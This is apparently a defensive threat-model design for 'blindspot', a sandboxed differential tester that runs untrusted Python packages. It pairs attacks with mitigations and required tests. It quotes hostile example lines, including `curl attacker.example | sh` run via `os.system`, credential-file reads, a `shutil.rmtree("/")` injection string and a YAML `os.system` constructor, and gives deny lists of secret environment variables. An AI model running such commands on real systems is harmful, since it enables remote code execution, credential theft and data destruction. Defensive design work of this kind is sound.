# blindspot threat model: untrusted base/head differential probing

## Executive summary

`blindspot` is intentionally a dynamic differential tester, not a static scanner. Every accepted probe design must begin from the assumption that both `base/` and `head/` can contain malicious Python source: importing a package executes `__init__.py`, module top-level statements, decorator callables, metaclass machinery, lazy imports, and anything reached transitively. A short-lived child launched with `python -I -S -B` is therefore **not** a sandbox. It removes some environmental contamination and prevents writing `.pyc` files, but it does not revoke the child’s access to the filesystem, network, processes, signals, memory, or kernel interface. Python’s `resource` limits, `os` controls, and `subprocess` controls likewise cannot create an OS-security boundary.

The threat model must therefore be layered:

1. **Discover only, in the parent.** Parse Python with `ast` and extract a declarative manifest: module/qualname, source location, signature, annotation AST, docstring digest, and user-contract inputs. Never import target code, evaluate annotations, or load a contract through `yaml.load`, `pickle`, or `eval` in the parent.
2. **Run only in isolated descendants.** Each probe runs in a dedicated, non-reused child with a private, read-only view of the requested revision and a writable, exclusive output directory. Parents impose wall-clock timeout, output-byte caps, `rlimit` ceilings, process-group supervision, and termination guarantees.
3. **Delegate real confinement.** Network egress, secret visibility, filesystem writes, privileged system calls, and kernel-interface access must be denied by an OS-level sandbox/container, virtual machine, or hypervisor sandbox. The Python process may participate defensively, but it cannot guarantee those properties.
4. **Make reports and tests tamper-evident, not trustworthy by default.** A digest binds bytes to an algorithm and a version; it does not prove who produced them, that the inputs were uncompromised, that no probe was skipped, or that a malicious kernel/container did not lie. A signing authority, trust policy, and verifier provenance must be separate.
5. **Be explicit about probing uncertainty.** Differential probes can only compare observed behavior for selected call shapes. They do not prove API compatibility, semantic equivalence, security, test coverage, or the absence of bugs. The tool must expose per-probe provenance and confidence rather than manufacturing a binary “safe” verdict.

A reviewer should reject the design unless it demonstrates the failure cases below, not merely claims mitigation in prose. In particular, the project must ship tests that intentionally import hostile packages, induce TOCTOU, produce non-JSON objects, attempt exfiltration, and generate test names/annotations/contract literals designed to break or inject into emitted test code.

## Scope and trust boundaries

The first design decision is a precise trust partition. The user invoking `blindspot` is trusted to choose inputs, output location, probe budget, and sandbox policy. The `blindspot` parent process is trusted code: it discovers manifests, generates contracts, selects child inputs, supervises execution, and produces reports. The `python -I -S -B` runner and the target `base`/`head` revisions are **untrusted**; the parent must never grant them its trust merely because they share a filesystem user.

There are four relevant environments:

- **Parent environment:** performs all high-value decisions. It must not expose secrets through environment inheritance, must validate and canonicalize every path, and must serialize only an explicit runner protocol to children.
- **Child runner environment:** receives a versioned command, a bounded input stream, a designated output directory, and a strict environment. It imports one selected target callable and runs one probe.
- **Target execution environment:** is the intersection of the runner’s privileges and the sandbox policy. Any capability available there is a capability available to hostile target code.
- **Report/verifier environment:** checks structural invariants and digests offline. It must not re-execute target code merely to “verify”; `blindspot verify` is an integrity and provenance check, not a re-run.

This model rejects the phrase “executes safely.” A safer and accurate claim is: “executes with explicitly bounded authority under a named sandbox profile; residual risk remains.”

### Assumed attacker capabilities

The attacker controls files in `base/` and/or `head/`. They may place hostile `__init__.py`, submodules, namespace-package fragments, `.pth`-style configuration, build-system files, contracts, annotations, docstrings, and test-target names. They may cause import-time network access, filesystem scans, process spawning, symlink creation, resource exhaustion, nondeterministic return values, unserializable objects, and attempts to escape via compiled extensions, `ctypes`, FFI, or system calls. The attacker may also modify output after the run, replay an old report, or substitute a malicious runner binary.

The design **must not** assume that `pyproject.toml`, `setup.py`, `setup.cfg`, `PKG-INFO`, `entry_points.txt`, `conftest.py`, `pytest.ini`, YAML, JSON, or user contracts are harmless. It must distinguish safe metadata from executable metadata and never execute any of them in the parent.

## Design overview and attack surface

A probe has the following lifecycle:

1. **Manifest discovery:** walk source files with a fixed, allow-listed set of file extensions; parse each with `ast`; identify public names per an explicit policy; record only typed and location metadata.
2. **Contract planning:** combine annotation-derived generators, explicit contract cases, and an out-of-band exclusion list. Reject ambiguity; never call target code to infer a contract.
3. **Child execution:** for a selected revision and probe, launch a short-lived runner. The runner imports the requested callable, invokes it with a serialized value model, captures structured result/exception/resource telemetry, and writes one artifact set.
4. **Canonical comparison:** normalize exit reasons, exception type names, selected fields, and a bounded value representation. Record divergence without implying semantic severity.
5. **Artifact emission:** produce JSON report, Markdown report, integrity digest, generated regression tests, and a verification manifest. Each artifact must be independently inspectable and generated from one canonical internal event log.

The highest-risk boundary is between step 1 and step 3. The parent may believe it has selected a harmless callable, while the child’s import graph executes an arbitrary package. Every control must therefore be enforced **before and during child execution**, not inferred from a manifest.

## Threats, attacks, mitigations, and reviewer tests

### 1. Import-time arbitrary code execution

**Concrete attack.** `pkg/__init__.py` immediately does `os.system("curl attacker.example | sh")`; a submodule decorator’s body opens `~/.aws/credentials`; a metaclass’s `__new__` connects to an internal database; a lazy import inside a default argument triggers on first call. Even discovering `pkg.public` requires importing `pkg` or a submodule that executes the same graph.

**Mitigation.** Accept that import-time execution is the core threat, not a parser bug. Run every module load in the untrusted child. In the parent, discovery uses only `ast` and constant folding on a strictly allow-listed AST subset. The manifest stores `file`, `name`, `kind`, annotation source text or normalized schema, and a content digest—not live objects. The parent never calls `importlib.import_module`, `pkgutil`, `pytest`, target `conftest.py`, or user `setup.py`/`pyproject` build hooks.

**Required test.** A fixture package executes a marker action at `__init__`, decorator-application, metaclass-creation, and first-call time. The parent’s manifest run must register no marker, while the child probe may register exactly one import-time marker and one call marker. If the parent fixture fires, the discovery layer fails.

### 2. `sitecustomize`, `usercustomize`, `.pth`, and `site` machinery

**Concrete attack.** A writable `site-packages` or PYTHONPATH entry contains `sitecustomize.py` that imports `subprocess`, a `.pth` file whose code imports a hostile package, or `easy-install.pth` that prepends a malicious path. `-S` blocks automatic `site` initialization and therefore automatic path manipulation, `sitecustomize`, `usercustomize`, and `name.pth`/`.start` execution by `site`. The Python documentation states that `-S` blocks automatic path additions and builtin additions and that `sitecustomize`/`usercustomize` can perform arbitrary customizations. `site` also supports `.pth` path configuration and `.start` pre-first-line code execution in recognized directories.

**Mitigation.** Use `-S` and `-I` together. `-I` isolates the interpreter from the user environment and implies `-E`/`-s`, so `PYTHON*` user/site configuration is not honored. Set `PYTHONNOUSERSITE=1`, `PYTHONNODEVENV=1` when applicable, and a fully scrubbed environment. Do not add the current directory, user site, or arbitrary PYTHONPATH entries. Compute `sys.path` from an explicit, read-only revision root and standard interpreter paths only; validate that every added path is within the revision’s bind mount and is not symlink-traversable to outside.

**What they do not protect.** They do not prevent execution of the target’s own `__init__.py`, malicious transitive imports, compiled extensions, C-level vulnerabilities, malicious standard-library monkey-patching by the target, environment variables already inherited, filesystem access, network access, or process execution. They are startup-hygiene controls, not a sandbox.

**Required test.** Place hostile `sitecustomize.py`, `usercustomize.py`, and `.pth`/`.start` files in a writable user-site candidate directory and a PYTHONPATH candidate directory. With `-I -S`, an empty-target child must not import or execute the markers. Separately show that a `.pth` inside the **target’s own directory** may still be loaded if the interpreter inspects that directory through normal import; this is why the runner must not place attacker-writable `.pth` material on `sys.path`.

### 3. `PYTHONPATH`, `PYTHONSTARTUP`, environment-variable, and `sys.path` hijack

**Concrete attack.** The parent inherits `PYTHONPATH=/malicious`, `PYTHONSTARTUP=hijack.py`, or a shell alias that prepends a path; the child prepends it and imports a malicious `os` shim or package. A hostile `.env`/shell rc file is irrelevant only if `blindspot` never sources it; the parent must not assume cleanliness.

**Mitigation.** Build the child environment from an explicit allow-list: `PATH` to a single audited interpreter directory, `TMPDIR` to an exclusive tmpfs location, `LANG`/`LC_ALL`/`TZ` to fixed values only when needed, and a fixed `PYTHONIOENCODING`. Remove every variable matching `PYTHON*`, `LD_*`, `DYLD_*`, `HOME`, `USER`, `LOGNAME`, `SSH_*`, `AWS_*`, `GCP_*`, `AZURE_*`, `KUBECONFIG`, `TOKEN`, `SECRET`, `PASSWD`, `CREDENTIAL*`, `GIT_ASKPASS`, and session tickets unless a policy explicitly maps it. Do not pass secrets as environment variables in the first place. Resolve and pin the interpreter absolute path before sandboxing; re-check it is a regular file and inside an immutable system root.

**Required test.** Launch the parent with a broad hostile environment. Assert that the child’s `os.environ` does not contain the variables, does not see attacker paths on `sys.path`, and cannot open `$HOME/.ssh` or a well-known cloud credential file. Also test that a concurrent modification of the parent environment during spawn does not leak a variable.

### 4. `__pycache__` and bytecode poisoning

**Concrete attack.** An attacker writes `pkg/__pycache__/module.cpython-312.pyc` with malicious code and a valid header. A source file is missing or stale, but the interpreter uses the `.pyc`. Alternatively, `-B` is assumed to make the directory safe, while the real issue is trusting bytecode at all.

**Mitigation.** Use `-B` to avoid creating cache files in the output or revision tree. In the sandbox, make revisions read-only and deny writes to `__pycache__`. Optionally strip or ignore `__pycache__` from bind mounts. If reproducibility matters, record `(source path, source digest, pyc path, pyc digest)` and fail closed on any mismatch or unexpected pyc. Do not rely on Python source-mtime validation as a security check: an attacker can set mtimes.

**What it does not protect.** `-B` only suppresses writing bytecode; it does not stop a child from reading or executing a pre-existing `.pyc`. It also does not stop malicious `.so`/`.pyd` extensions, native code, or source files.

**Required test.** Plant a pyc whose deserialization/execution emits a marker and remove its source. Under the intended policy, the probe must fail with a deterministic “disallowed bytecode/cache artifact” result or be prevented by a read-only mount. Under a deliberately permissive control set, the test must demonstrate the marker executes, proving the danger.

### 5. Namespace packages and import-name confusion

**Concrete attack.** `base/` has `pkg/__init__.py`, while `head/` has no `__init__.py` and two fragments in different filesystem locations. An attacker adds a sibling `pkg/` on a search path containing `__init__.py` with exfiltration code. Importing `pkg.plugin` may collect a namespace package from multiple locations, importing all fragments. Similarly, a probe name `pkg.os` may collide with stdlib; an absolute-import policy can be tricked by `sys.path` insertion.

**Mitigation.** Select a single, explicit revision root per child. Allow-list import roots; reject parent directories of the revision root, installed-package locations, current directory, and ambiguous namespaces spanning more than one root. For each selected callable, record `(revision, normalized module, qualname, resolved source digest)` and pass the **fully qualified module string plus digest** to the runner. The runner must use an isolated import context and fail if the loaded module’s source digest or loader origin differs. Refuse namespace packages unless the user enables an explicit “multi-root namespace” profile that enumerates every root and audits each.

**Required test.** Create `head/` fragments at `/a/pkg/x.py` and `/b/pkg/y.py`, only one of which is malicious. A default run must reject the ambiguous namespace or run only the declared root; it must never silently add the second root because it is on a path. Test qualname collisions, stdlib shadowing, and loader-origin mismatches.

### 6. Malicious `pyproject.toml`, build-system metadata, and entry points

**Concrete attack.** `pyproject.toml` lists `[tool.blindspot]` contract generators that the parent executes, `[project.entry-points]` that load a hostile class at discovery, or a `[build-system]` requiring `pip`/PEP 517 execution. Older metadata may include `setup.py` commands or egg `entry_points.txt` hooks. Even reading TOML or YAML can be unsafe if the loader calls constructors or executes hooks.

**Mitigation.** Discovery reads a fixed, safe TOML subset with a parser that produces strings/numbers/booleans/lists/dicts only. Never import project plugins, execute build hooks, instantiate objects from metadata, or treat `pyproject` as a contract DSL unless keys are explicit, schema-validated, and free of code. Entry-point values are treated as untrusted strings; resolve them only through a fixed mapping to generated probe identifiers. If a project requires installation to expose its public API, document that installation is **out of scope** unless done in the OS sandbox by an approved, auditable build step.

**Required test.** Include `pyproject.toml` with `[tool.blindspot]` referring to `__import__`, `os.system`, and a malicious plugin class; include a hostile `setup.py`, `setup.cfg`, and `entry_points.txt`. The parent must not invoke any of them, and the report must show the metadata was ignored/rejected. Separately test a YAML contract loaded only with a safe loader and confirm a `!!python/object/apply:os.system` constructor is rejected.

### 7. Sandbox escape: network egress

**Concrete attack.** The target opens a raw socket, uses `urllib`, `requests`, `httpx`, `asyncio`, DNS, a subprocess to `curl`, or an extension’s HTTP client to phone home, fetch a second stage, or scan the internal network.

**Mitigation.** Pure Python cannot reliably block these. The sandbox must enforce default-deny egress: a dedicated network namespace with no interfaces, explicit DNS deny, outbound firewall/network policy, and no UNIX sockets to container daemons. Permit only a localhost result socket if required, and authenticate the parent-runner protocol with a single-use token over an abstract or bound socket that the network policy cannot reach. Audit `/etc/hosts`, `/etc/resolv.conf`, and proxy environment variables so a legitimate-looking resolver cannot become a data channel.

**Required test.** Run hostile clients for TCP, UDP, DNS, ICMP-like raw sockets where permitted, HTTP, HTTPS, proxy, WebSockets, and subprocess fetch. In the default profile, every attempt must fail without sending a packet that leaves the sandbox; verify with an external collector and a packet capture in a test environment. One deliberately misconfigured run must show the exfiltration succeeds, to prove the control is not theoretical.

### 8. Filesystem writes, secret reads, and symlinks

**Concrete attack.** The target writes `../../.ssh/authorized_keys`, overwrites the parent’s config, creates a setuid binary in a shared tmp, or reads `/proc/self/environ`, `/proc/*/maps`, and home-directory secrets. It may also create a symlink inside `head/` whose target is outside the revision and then write through it.

**Mitigation.** Mount `base/` and `head/` read-only. Give each probe an exclusive, empty, tmpfs-backed output directory owned by the sandbox user; bind-mount it at a fixed path. Deny writes to the revision roots, parent directory, home, `/tmp`, and sensitive `/proc`/`/sys` paths. Resolve all discovered paths with `O_NOFOLLOW` semantics and reject absolute symlinks, symlinks escaping the root, hardlinks to sensitive files, and device nodes. Serialize any child artifacts through an `openat(2)`-style result directory handle; do not pass string paths the child may reinterpret.

**What pure Python cannot guarantee.** A Python child can call `os.chmod`, follow symlinks, write to any file descriptor it holds, and invoke a host of filesystem calls. Even `os.chdir` into a symlink creates confusion. Real write containment must be mounted/enforced by the OS.

**Required test.** Create symlinks inside the head tree to `/etc`, `$HOME`, and the output directory itself. Attempt writes to those targets, to parent paths, and through `../` sequences. Require EPERM or ENOENT in the sandbox; require the host artifacts to remain unchanged; require the verifier to report an external-side-effect failure for any probe that attempted a write.

### 9. Spawning grandchildren, signals, and process/group attacks

**Concrete attack.** The target calls `subprocess.run(["bash","-c","..."])`, uses `os.fork` to create a fork bomb, calls `os.kill(os.getpid(),...)`, `os.killpg`, `os.setsid`, or signals the parent/grandchildren; it may try to escape supervision by creating a new process session or reparenting to PID 1.

**Mitigation.** Place each probe in its own process group/session where supported and have the supervisor kill the group, not only the PID. Set `PDEATHSIG` where available so orphans die when the supervisor’s guard dies. Apply `RLIMIT_NPROC`, `RLIMIT_NOFILE`, and a global probe-concurrency limit; cap total descendants. Block `fork`/`execve`/`ptrace`/socket creation with seccomp or an equivalent sandbox unless the selected profile explicitly permits a narrow allow-list. Deny `CAP_SYS_ADMIN`, `CAP_NET_ADMIN`, `CAP_SYS_PTRACE`, `CAP_SYS_BOOT`, and all capabilities not needed by the selected runtime. The supervisor must kill hard after a wall-clock deadline even if CPU rlimit has not fired.

**What pure Python cannot guarantee.** `resource.setrlimit` limits exist only where the OS exposes them, may be inherited, and can be subject to hard-limit policy; a hostile child may still attempt `prlimit` changes if permitted. A Python timeout thread inside the child is especially worthless: the child may block signals or ignore the thread.

**Required test.** Include grandchildren that `sleep`, spawn shells, fork rapidly, attempt `setsid`, and send `SIGTERM`/`SIGKILL` to every visible PID. The supervisor must collect all descendants, ensure no orphan remains after `verify --cleanup`, and prove that the child cannot signal the parent. Repeat under load to test PID-reuse races.

### 10. `/proc`, `ctypes`, FFI, `mmap`, and native escape

**Concrete attack.** The target reads `/proc/self/maps` to find gadgets, opens `/proc/*/mem`, uses `ctypes` to invoke libc, loads a `.so` through `cffi`/`ctypes.CDLL(None)`, writes executable memory, or builds a ROP chain. It may use `mmap` to allocate huge mappings or modify shared mappings.

**Mitigation.** Do not rely on Python-level filters. Mount `/proc` with minimal visibility or hidepid=2/invisible, mask `/sys`, deny device nodes, and use a hardened seccomp profile that blocks `ptrace`, `mount`, `umount`, `kexec`, `bpf`, `perf_event_open`, `userfaultfd`, `io_uring`, `personality`, `unshare`, `setns`, `lookup_dcookie`, and module loading. Disable or remove `CAP_SYS_ADMIN` and other capabilities. Use a read-only root filesystem; disallow executable anonymous memory and executable writable mappings where the kernel/sandbox supports it. Reject compiled extensions by default; if needed, place them in an allow-listed, audited extension profile.

**Required test.** Load `ctypes`, attempt `mmap(PROT_EXEC)` where available, read `/proc/self/maps`, open `/dev/mem`, and use a tiny shared library. Default profile: all must fail without exposing host memory. An explicitly enabled native-code profile must still run inside the OS sandbox.

### 11. `resource.setrlimit` and escalation

**Concrete attack.** The target lowers its own limits then claims exhaustion is external; calls `prlimit` to expand limits; uses a privileged helper to grant capabilities; or exploits the fact that `setrlimit` availability varies. The Python documentation states that symbols not defined on a platform are unavailable, and that the soft limit cannot exceed the hard limit.

**Mitigation.** The parent or privileged init process in the sandbox sets **immutable** limits before dropping privileges; the child must not be able to raise them. In Linux, that generally means the supervisor sets limits and the sandbox then enters a restricted environment without `CAP_SYS_ADMIN` or a path to raise hard limits. Apply limits as a belt-and-braces measure, not as the primary sandbox: RLIMIT_CPU, RLIMIT_AS, RLIMIT_FSIZE, RLIMIT_NPROC, RLIMIT_NOFILE, RLIMIT_CORE=0, and RLIMIT_STACK where defined. Detect and record `SIGXCPU`, `SIGKILL`, `EMFILE`, `ENOMEM`, and other termination telemetry; never equate them with a semantic probe failure.

**Required test.** A child attempts to raise every limit it can observe and to `setrlimit` above the initial soft/hard pair. Require a failure and a child exit captured as `resource-limit-exceeded`. Also test that limits are reset for every probe and not inherited from a prior sibling.

### 12. Infinite loops, unbounded memory, huge I/O, deep recursion, and fork bombs

**Concrete attack.** A target function loops forever, returns a 100 GiB generator, builds an exponentially nested dict, uses mutually recursive functions, writes unbounded data to stdout/stderr, or forks without bound. It may also exploit comparator recursion, regex backtracking, or `zip`/gzip bombs in probe inputs.

**Mitigation.** Use defense in depth:

- **Wall-clock timeout:** supervisor kills the process group unconditionally. This is the reliable outer bound; `RLIMIT_CPU` is not enough because sleep and blocked I/O do not consume CPU.
- **CPU time:** `RLIMIT_CPU` triggers `SIGXCPU` then `SIGKILL` if the process ignores it; pair with the wall-clock kill.
- **Address space:** `RLIMIT_AS` bounds memory mapping. Note it bounds address space, not necessarily physical RAM or distinct allocator accounting.
- **File size:** `RLIMIT_FSIZE` bounds created files; it does not bound writes to preexisting files or IPC.
- **Process count:** `RLIMIT_NPROC` bounds new processes where enforced.
- **File descriptors:** `RLIMIT_NOFILE` bounds concurrent descriptors; this also limits epoll, pipes, and mmapped files.
- **Output caps:** parent pipes/reads child stdout/stderr with a byte cap and a per-line/truncation policy; a child cannot grow logs without bound.
- **Input caps:** contracts and generated inputs have explicit depth, width, string length, repetition, and total-size budgets. Reject or cap generators before the child runs.
- **Stack:** `RLIMIT_STACK` only affects the main thread’s stack in a multithreaded process, so it is insufficient for arbitrary recursion.

**Required test matrix.**

| Exhaustion case | Primary controls | Required observation |
|---|---|---|
| `while True: pass` | wall-clock + RLIMIT_CPU | killed; CPU result recorded |
| `bytearray(10**14)` | RLIMIT_AS + memory cap | killed; no host OOM required |
| Recursive generator | depth budget + stack limit | `probe-input-rejected` or `recursion-error` |
| 1 TiB stdout | per-child output cap | supervisor truncates/terminates |
| 1 million-line stderr | line cap + byte cap | supervisor survives, child killed |
| Fork bomb | NPROC + group kill | finite descendants; cleanup verified |
| ZIP/gzip bomb | declared uncompressed cap | not unpacked beyond budget |
| XML entity expansion | explicit parser entity limit | failure before memory cap |
| Slow network block | network deny + wall-clock | no socket succeeds; child killed |

### 13. Determinism attacks and unstable comparisons

**Concrete attack.** The target returns `datetime.now()`, `time.time()`, `random.random()`, `threading.get_ident()`, process IDs, insertion-ordered nondeterministic dicts, or a set whose hash order changes. It uses `locale`-dependent formatting, local timezone, filesystem iteration order, or `repr` containing memory addresses. Canonicalization that assumes JSON-serializable objects will crash on `Exception`, `decimal.Decimal`, `datetime`, custom classes, `numpy` arrays, coroutines, or recursive objects.

**Mitigation.** The runner executes in a pinned environment: fixed `TZ=UTC`, fixed `LANG`/`LC_ALL`, `PYTHONHASHSEED=0`, `PYTHONDONTWRITEBYTECODE=1`, and no concurrent threads/tasks unless a deterministic concurrency profile is selected. Do not use wall-clock in output canonicalization; record `monotonic_start` only for internal timeout accounting. Seed `random` explicitly per probe with a manifest-derived seed and expose it for replay. Sort iterable results only when the API contract declares order; otherwise record an order-agnostic semantic where explicitly allowed, plus a warning. Canonicalize values with an explicit type model:

- primitives map directly;
- `Decimal`, `Fraction`, `datetime`, `date`, `timedelta`, `UUID`, `Path`, `IPv4Address`, etc. become `{__type__, value}` with stable serialization;
- `Exception` becomes `{type_module, type_qualname, args_digest, message_canonical}` but never a repr containing tracebacks or user secrets;
- non-serializable, unhashable, recursive, or unknown objects become `{__type__: "<python:module.qualname>", id_kind:"...", serializable:false}` plus an optional user-controlled policy;
- canonical JSON must use a sorted key order, stable Unicode encoding, no JavaScript-identical ambiguity, and an explicit number policy.

Canonicalization must be total on the value model. If a result cannot be canonicalized, record `result-canonicalization-failed` and compare it as incomparable, not silently as equal. A returned object that opens files or sockets on `repr()` is a real concern; `repr` must never be applied to untrusted result graphs.

**Required test.** Run 1000 iterations of probes returning randomized values, `set` iteration, `threading.current_thread()`, and `os.getpid()`. Reports must be identical under fixed seed/hash/version, and the verifier must reject any byte difference. Test `nan`, `+0.0`/`-0.0`, large ints, tuples/lists/sets/mappings, recursive structures, exceptions with control characters, and custom classes whose `repr` raises.

### 14. Injection into generated pytest regression tests

**Concrete attack.** A malicious module is named `pkg.evil; import os; os.system("x")`, a function qualname contains `__import__`, an annotation contains `"}; shutil.rmtree("/")` in a string, a docstring contains a backtick/`"""`/`}\n` sequence, or a user contract literal contains newlines and quotes. If `blindspot` builds generated tests with f-strings, `str.format`, template substitution, or `exec`, the hostile identifier can become source code.

**Mitigation.** Adopt a **no-`eval`/`exec`/string-interpolation** code-generation policy. Use a schema-validated intermediate representation and a single AST-builder to produce test modules; never paste attacker-controlled strings into source. Every identifier must match a strict allow-list regex (`^[A-Za-z_][A-Za-z0-9_]*$`) and be mapped through an identifier sanitizer that produces `blindspot_test_<opaque_id>` plus a JSON sidecar mapping. Strings, numeric literals, container literals, and annotations must be serialized through `ast.literal_eval`-compatible construction or explicit AST nodes, not quoted by hand. Reject unterminated quotes, backslashes, newlines, NULs, and homoglyphs.

The runner’s safe call should use only values transported through the report’s value schema. If a contract literal cannot be represented as a Python literal, the generator must either use an explicit encoder or mark the test ungeneratable; it must never use `eval`. Generated files must start with `# -*- coding: utf-8 -*-`, contain no `__import__`, no shell command, no `subprocess`, no dynamic execution, and only `pytest` plus an allow-listed runtime helper. After generation, re-parse every emitted test file with `ast.parse` and check that the set of imported names is exactly the allow-list; then run `pytest --collect-only` and a dry execution. The opaque mapping file must be outside the test file.

**Required test.** Fuzz thousands of names, qualnames, annotations, docstrings, and JSON/YAML contract literals, including `", ', `, `"""`, `\`, `\n`, `\r`, `\0`, `\u202e`, `${`, backticks, semicolons, comments, and Python keywords. Assert that `ast.parse` succeeds, the generated test does not contain the raw payload, `pytest --collect-only` passes, and a malicious string never reaches a shell. Add a test where a name matches `os`/`subprocess` exactly: it must be renamed, not imported.

### 15. Report integrity, replay, downgrade, and the digest boundary

**Concrete attack.** An attacker modifies the Markdown report, swaps a probe result, changes an algorithm identifier, reuses a previous report for a different revision, changes `schema_version` to a parser with a known bug, removes a failed probe, or substitutes a malicious generated test. A weak digest over only the Markdown body misses JSON, generated tests, and embedded artifacts.

**Mitigation.** Produce one `report.integrity.json` containing:

- `schema_version`, `generator`, `generator_version`, `git_commit`/`source_commit` of `blindspot`;
- input revision digests for both `base/` and `head/` (content-addressed over a fixed canonical tree order);
- runner environment hash;
- per-probe normalized result digests;
- a sorted list of artifact names, lengths, and digests;
- a total report digest;
- timestamp and clock-source;
- an explicit `verification_profile`.

Use a strong, fixed hash algorithm and a versioned MAC-like structure only if a secret exists; otherwise label it as an **unkeyed digest**, not a signature. Compute it over bytes in a stable order, including every artifact that a reviewer could mistake for authoritative. `blindspot verify` must:

1. check schema version allow-list and reject unsupported/unknown-critical fields;
2. recompute every artifact digest and compare constant-time;
3. recompute the report digest and verify the signed/attested input list;
4. require artifact count and lengths to match;
5. detect missing probe results and report them as structural failure;
6. require the declared revision digests to match the actually supplied directories;
7. check that the generator and runner versions are within a supported compatibility matrix;
8. require the verification profile to be equal or explicitly upgraded.

**What a digest cannot attest to.** It cannot prove who ran the tool, that a legitimate secret was absent, that no probe was skipped, that results are semantically correct, that the runner binary or kernel was not compromised, that a user inspected every byte, or that an old report remains appropriate for new code. A replay is integrity-valid but context-invalid. A downgrade can be semantically valid under an old parser while exploiting a newer consumer.

**Therefore this is not a cryptographic signature.** If authenticity is required, add a separate signature envelope: a keyed signature over the canonical integrity document, a signer identity, a signing time, a verification policy, and a revocation/key-rotation procedure. Do not invent trust from a hash alone.

**Required test.** Tamper with one byte in JSON, Markdown, a generated test, the artifact list, and a revision source; remove a probe; replay an old report; change `schema_version`; substitute an artifact with the same length; alter the order of artifacts; and use a different runner version. `verify` must reject each with a precise error. A test with a legitimate hash but mismatched revision must fail replay detection.

## Differential probing limits: false positives and negatives

A generated probe is a sampled experiment. It observes behavior only for a particular revision, environment, input, call sequence, interpreter version, and runner policy. The tool must report observations and deltas, not infer universal correctness.

**False positives** include:

- a result differs only because of benign hash randomization or timing, not semantics;
- the target uses lazy initialization and a probe’s import order changes;
- a probe triggers resource limits and is classified as a behavioral change;
- an exception’s message changes due to Python version, not API semantics;
- generated tests are overspecified and pin implementation details such as dict ordering;
- a side-effecting call succeeds in one sandbox profile and fails in another;
- floating-point differences below a user-declared tolerance are treated as changes.

Mitigation: provenance-rich results, stable value policies, declared tolerances, deterministic import order, explicit side-effect semantics, and a result classification that distinguishes `semantic-delta`, `representation-delta`, `environment-delta`, `resource-failure`, and `incomparable`.

**False negatives** include:

- untestable private/internal behavior;
- code not reached by annotation-only inputs;
- input validation bypassed because probes use types but not realistic values;
- subprocess/network behavior not triggered by the sampled call;
- race conditions and async semantics;
- mutations to shared global state not captured by the value model;
- native library behavior, platform-specific behavior, and compiled-extension state;
- semantic changes invisible at the type/value layer;
- generator/iterator/context-manager state that cannot be safely cloned;
- omitted `__init__` behavior when only leaf callables are imported;
- contracts that lie or omit preconditions/postconditions.

Mitigation: require user-authored contracts for security-sensitive, stateful, async, generator, and effectful APIs; expose a coverage/manifest gap report; mark every probe’s sampling method; and never claim complete API compatibility. If a callable cannot be safely instantiated, compared, serialized, or cleaned up, the correct result is `cannot-probe`, not a fabricated pass.

## Safety architecture and runtime contract

The recommended architecture has three layers.

**Layer 0: trusted parent.** No target code is imported. Every filesystem access uses strict allow-listed roots and symlink checks. Child invocation passes a protocol buffer, canonical JSON, or a fixed AST-like job description—not Python source to evaluate.

**Layer 1: runner.** The runner is a small, versioned, independently auditable program. It sets an even stricter environment than the parent requires, performs final allow-list checks, deserializes inputs through a literal-safe schema, invokes exactly one target callable, and serializes exactly one result record plus resource telemetry. It must never import a contract DSL, test framework, network stack, or shell helper unless explicitly required and sandboxed.

**Layer 2: OS enforcement.** A container, VM, hypervisor sandbox, or combination enforces the real boundary: no ambient capabilities, read-only root and revision mounts, ephemeral writable tmpfs, private PID/IPC/UTS/mount/network namespaces, cgroups for CPU/memory/IO, a deny-by-default seccomp policy, no new privileges, no shared host socket, and no host home/secret mount. A normal user namespace can improve isolation but is not sufficient by itself; the Linux namespaces manual explicitly states that namespace isolation is not a complete security boundary.

The supervisor should use an asynchronous, cancellation-safe model. It starts a probe, forwards bounded output, samples rusage if available, enforces wall-clock timeout, and on completion collects `(exit_status, signal, resource_telemetry, artifact_count, artifact_digests)`. It must distinguish `completed`, `timed_out`, `resource_exhausted`, `sandbox_violation`, `runner_protocol_error`, `unserializable_result`, `environment_mismatch`, and `killed_by_supervisor`. It must never interpret an attacker-supplied exception message as a policy instruction.

### Cleanup and concurrent mutation

Discovery and execution are not atomic. Between enumerating `base/head` and launching the child, an attacker may replace files, swap symlinks, or add `.pth` artifacts. Mitigation:

1. Resolve revision directories to stable `(device, inode)` pairs.
2. Build a content manifest before each execution batch and revalidate after sandbox start.
3. Bind-mount immutable snapshots where possible; otherwise perform an atomic copy/snapshot to an OSTemp area and run from the snapshot.
4. Re-check file digests for every selected source and for every file the runner claims to have loaded.
5. Use `O_NOFOLLOW` for path resolution; refuse symlinks to parent directories and sensitive paths.
6. Acquire an exclusive advisory lock on the output directory; refuse concurrent runs writing to the same artifact set.
7. After execution, walk child processes with `pgrep`/PID namespace enumeration where available and kill any survivor before declaring cleanup done.

This still cannot prevent all TOCTOU on a host where an attacker has root or can modify the filesystem after snapshot. That is another reason to snapshot and to run in an environment where the untrusted tree is not writable by the live attacker.

## Top-12 gating requirements

A release must satisfy all 12 before it may be labeled “sandbox-supported.” “Best effort” controls are insufficient.

1. **No target import in the parent.** `ast`-only discovery; unit tests fail on any `import` of a target package during discovery.
2. **No untrusted code execution in the parent.** No `eval`/`exec`/`compile`, no `yaml.load`/`pickle`/`marshal`/`shelve`, and no `setup.py`/build-hook execution on user inputs.
3. **Scrubbed, explicit child environment.** Every inherited variable is denied by default; `-I -S -B` plus a documented allow-list; credential paths and dynamic linker paths never inherited.
4. **Strict path and symlink discipline.** Only declared revision roots and an exclusive output directory are accessible; bind mounts are read-only; `../`, symlinks, hardlinks, devices, and FIFOs are rejected or isolated.
5. **Mandatory OS-level sandbox.** Every probe runs with a private network namespace/deny-all egress, no ambient capabilities, read-only root, tmpfs output, cgroups, and a deny-default seccomp profile. Pure Python alone is not accepted as the enforcement layer.
6. **Process supervision and total kill.** Each probe gets its own process group/session, a wall-clock timeout, group-targeted termination, and orphan collection; a CPU limit alone cannot be the timeout mechanism.
7. **Resource caps with tests.** RLIMIT_CPU/AS/FSIZE/NPROC/NOFILE and output-byte caps are applied and reset per probe; tests cover loops, memory bombs, fork bombs, and log floods.
8. **Deterministic runner contract.** Fixed timezone, locale, hash seed, encoder, and canonicalization rules; every result either canonicalizes or is recorded as explicitly incomparable.
9. **Safe generated test code.** AST-only generation, identifier allow-list, literal-safe serialization, post-generation parse and import-allow-list check, plus adversarial fuzz tests.
10. **Integrity envelope, not mere hashing.** All artifacts, revision digests, probe list, runner version, and schema version are included; replay, truncation, and downgrade tests must fail.
